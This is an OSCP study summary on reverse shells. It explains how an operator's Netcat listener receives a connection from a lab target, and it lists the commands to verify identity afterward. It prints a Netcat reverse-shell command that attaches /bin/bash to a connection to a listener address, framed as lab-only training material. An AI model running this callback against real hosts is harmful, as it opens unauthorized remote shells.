---
title: "Reverse Shell — OSCP Study Summary"
clip: pwk-017
tags:
  - oscp/pwk-video
  - oscp/reverse-shell
---
# Reverse Shell — OSCP Study Summary

[← Bind Shell](016%20-%20Bind%20Shell%20%E2%80%94%20OSCP%20Study%20Summary.md) · [↑ Summary index](README.md) · [Docs home](../README.md) · [Ncat →](018%20-%20Ncat%20%E2%80%94%20OSCP%20Study%20Summary.md)

**Search tags:** #oscp/clip/pwk-017 #oscp/reverse-shell

## Contents

- [Summary](#summary)
- [Interpretation](#interpretation)
- [Exam workflow](#exam-workflow)
- [Commands](#commands)
- [References](#references)

## Summary

- In the reverse-shell lab, Bob's operator host listens on TCP/4444 and Alice's Linux host initiates an outbound connection with Bash attached; the operator then runs `id` and `uname`.
- The operator listens; the target initiates an outbound connection and attaches its shell. This changes the network direction but does not bypass egress filtering or routing controls.
- The shell has the privileges of the target-side process. Verify identity and host; the connection itself does not grant privilege escalation.
- The clip's Netcat `-e` command is implementation-specific and lab-only; check the current Exam Guide before selecting any exam shell method.

## Interpretation

- The operator's listener opens TCP/4444. The target initiates the connection, so outbound routing and firewall rules must permit it.
- The target attaches `/bin/bash` with `-e`; this option is absent in some Netcat versions. A connection alone does not prove a usable or privileged shell.
- `id` and `uname -a` identify the account and system returned through the lab shell. The recorded root identity is the course VM result, not a value to expect on another host.

## Exam workflow

1. **On the controlled operator host, start a listener:**

   ```cmd
   nc -nlvp 4444
   ```

Keep the listener reachable only from the authorized lab target. It waits for the target's outbound connection.

2. **On the authorized Linux lab target, initiate the reverse connection:**

   ```bash
   nc -nv 192.0.2.20 4444 -e /bin/bash
   ```

Replace the documentation IP with the controlled listener address. `-e /bin/bash` attaches Bash to the outgoing connection and requires a compatible Netcat build.

3. **Verify the session through the listener:**

   ```bash
   id
   uname -a
   ```

`id` reports effective identity and groups; `uname -a` reports kernel/system details. The course VM returned root, but do not assume another session has those privileges.

4. **If no connection arrives,** check the listener address/port, target route, outbound filtering, and Netcat's `-e` support. Close the listener and session after the authorized lab.

## Commands
**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

### Operator listener — isolated lab only

```cmd
nc -nlvp 4444
```

The operator waits on TCP/4444. `-l` listens, `-p` selects the local port, `-v` reports connections, and `-n` skips name lookups.

### Target callback — isolated lab only

```bash
nc -nv 192.0.2.20 4444 -e /bin/bash
```

Replace the documentation IP with the controlled listener. `-e /bin/bash` attaches a shell and is implementation-specific. After connection, verify identity with `id` and host details with `uname -a`. Netcat shell execution is not named by the current Exam Guide; do not assume this command is permitted during the exam.


## References

- [Current OSCP+ Exam Guide](https://help.offsec.com/hc/en-us/articles/360040165632-OSCP-Exam-Guide)

[← Bind Shell](016%20-%20Bind%20Shell%20%E2%80%94%20OSCP%20Study%20Summary.md) · [↑ Summary index](README.md) · [Docs home](../README.md) · [Ncat →](018%20-%20Ncat%20%E2%80%94%20OSCP%20Study%20Summary.md)
